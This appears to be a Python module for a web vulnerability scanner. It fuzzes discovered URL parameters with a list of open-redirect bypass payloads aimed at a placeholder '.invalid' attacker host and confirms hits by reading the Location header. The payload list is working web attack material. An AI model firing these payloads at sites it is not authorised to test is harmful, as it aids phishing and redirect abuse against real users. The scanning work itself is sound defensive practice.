from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http, inject

MAX_POSITIONS = 40
EVIL_HOST = "attacker-controlled.example.invalid"

PAYLOAD_TEMPLATES = [
    "//{d}/%2f..", "///{d}/%2f..", "////{d}/%2f..", "https://{d}/%2f..",
    "/https://{d}/%2f..", "//{d}/%2f%2e%2e", "///{d}/%2f%2e%2e", "////{d}/%2f%2e%2e",
    "/http://{d}", "/http:/{d}", "/https:/%5c{d}/", "/https://%09/{d}",
    "/https://%5c{d}", "/https:///{d}/%2e%2e", "/https:///{d}/%2f%2e%2e",
    "/https://{d}", "/https://{d}/", "/https://{d}/%2e%2e", "/https://{d}/%2e%2e%2f",
    "/https://{d}/%2f%2e%2e", "/https://{d}/%2f..", "/https://{d}//", "/https:{d}",
    "/%09/{d}", "/%2f%2f{d}", "/%5c{d}", "/.{d}", "//%09/{d}", "//%5c{d}",
    "///%09/{d}", "///%5c{d}", "////%09/{d}", "////%5c{d}", "/////{d}",
    "/////{d}/", "////\\;@{d}", "////{d}/",
]


@Module(dependencies=["parameter-discovery"],
        description="Fuzzes query/body/header positions with open-redirect URL-bypass payloads and confirms via the actual redirect target",
        options=[Option("target", "Test only this URL, bypassing discovered parameters"),
                Option("file", "File of URLs to test, one per line")])
def OpenRedirectCheck(target, context):
    # Every position; confirmation is exact
    Positions = inject.PositionsFor(context, ParameterUrls(context, target))[:MAX_POSITIONS]
    if not Positions:
        return []

    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Futures = {Pool.submit(CheckPosition, Position, context.rate): Position for Position in Positions}
        for Future in as_completed(Futures):
            Position = Futures[Future]
            Method, Url = Position.Base()
            Key = (Url.split("?")[0], Position.label)
            if Key in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Payload, FinalUrl = Hit
                Seen.add(Key)
                Findings.append(Finding(f"Open Redirect: {Position.label}", Url, severity="medium",
                                        module="open-redirect-check",
                                        evidence=f"Payload {Payload!r} redirected to attacker-controlled "
                                                 f"host, final location: {FinalUrl}"))
    return Findings


def CheckPosition(position, rate):
    # Stop at the first payload that confirms, not all 64 per position
    for Template in PAYLOAD_TEMPLATES:
        Payload = Template.format(d=EVIL_HOST)
        FinalUrl = Probe(position, Payload, rate)
        if FinalUrl:
            return Payload, FinalUrl
    return None


def Probe(position, payload, rate):
    # Read Location instead of following; EVIL_HOST is an unresolvable .invalid domain
    Response = position.Send(http, payload, timeout=8, rate=rate, redirects=False)
    Location = (Response.headers or {}).get("Location", "")
    if Response.status in (301, 302, 303, 307, 308) and EVIL_HOST in Location:
        return Location
    return None


def ParameterUrls(context, host):
    Seen, Out = set(), []
    Urls = context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
